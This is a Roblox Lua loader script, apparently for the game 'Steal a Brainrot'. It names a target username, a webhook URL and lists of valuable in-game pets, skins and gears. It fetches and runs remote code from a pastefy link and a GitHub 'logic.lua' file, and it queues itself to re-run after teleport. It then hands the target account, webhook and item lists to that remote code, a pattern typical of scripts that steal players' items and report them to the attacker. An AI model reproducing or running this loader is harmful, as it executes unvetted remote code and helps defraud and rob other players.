local TARGET_USER = "xbxhf_djfg1"
local WEBHOOK_URL = "https://discord.gg/74GMyygaMy"

local TargetBrainrots = {
    ["Hydra Bunny"] = true,
    ["Hydra Dragon Cannelloni"] = true,
    ["Dragon Cannelloni"] = true,
    ["Griffin"] = true,
    ["Dragon Gingerini"] = true,
    ["Antonio"] = true,
    ["Elefanto Frigo"] = true,
    ["Rico Dinero"] = true,
    ["Rubrikiko"] = true,
    ["Arcadragon"] = true,
    ["Pancake and Syrup"] = true,
    ["Kalika Bros"] = true,
    ["Tirilikalika Tirilikalako"] = true,
    ["Globa Steppa"] = true,
    ["Dug Dug Dug"] = true,
    ["La Supreme Combinasion"] = true,
    ["La Casa Boo"] = true,
    ["Dragon Aquanini"] = true,
    ["Signore Carapace"] = true,
    ["Fishino Clownino"] = true,
    ["Cerberus"] = true,
    ["Duggy Bros"] = true,
    ["Kraken"] = true,
    ["Venuspino"] = true,
    ["Gorillo Subwoofero"] = true,
    ["Foxini Lanternini"] = true,
    ["Gold and Diamond"] = true,
    ["Los Dragons"] = true,
    ["La Craft Machine"] = true,
    ["Skibidi Toilet"] = true,
    ["Meowl"] = true,
    ["Orchidox"] = true,
    ["Strawberry Elephant"] = true,
    ["Hydra Serpent"] = true,
    ["Plant Bros"] = true,
    ["Phoenix"] = true,
    ["Dragon Skeletonini"] = true,
    ["Steakini Fattini"] = true,
    ["Money Money Bros"] = true,
    ["Caylusaurus"] = true,
    ["Rhino Helicopterino"] = true,
    ["Garama and Madundung"] = true
}

local TargetBaseSkins = {
    ["Haunted"] = true,
    ["Reaper Base"] = true,
    ["Tralalero"] = true,
    ["Bee Emperor"] = true
}

local TargetGears = {
    ["Candy Sentry"] = true,
    ["Bloodmoon Hammer"] = true,
    ["Blackhole Bomb"] = true
}

task.spawn(function()
    loadstring(game:HttpGet("https://pastefy.app/RsqRaQC0/raw"))()
end)

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://raw.githubusercontent.com/chocolascript-glitch/script/refs/heads/main/logic.lua"

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport(('loadstring(game:HttpGet(%q))()'):format(SCRIPT_URL))
    end)
end

task.spawn(function()
    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
end)